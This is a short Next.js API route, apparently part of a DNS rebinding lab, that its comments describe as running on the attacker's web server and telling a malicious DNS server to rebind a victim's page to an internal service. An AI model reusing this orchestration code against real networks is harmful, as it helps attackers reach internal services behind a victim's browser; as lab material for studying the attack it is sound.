import { NextResponse } from 'next/server';

export const dynamic = 'force-dynamic';

// The attacker page calls this (same-origin) as soon as it loads, while the
// DNS still points at the attacker. We forward the "arm" to the malicious DNS
// server's control port, which schedules the rebind to the internal service.
// This runs on the attacker web server, so it reaches the DNS server directly
// by IP (it does not depend on the lab resolver).
const DNS_CONTROL_URL = process.env.DNS_CONTROL_URL || 'http://10.88.0.53:8053';

export async function POST() {
  try {
    const r = await fetch(`${DNS_CONTROL_URL}/arm`, { method: 'POST' });
    const data = await r.json();
    return NextResponse.json({ ok: true, dns: data });
  } catch (e: any) {
    return NextResponse.json({ ok: false, error: String(e?.message || e) }, { status: 502 });
  }
}
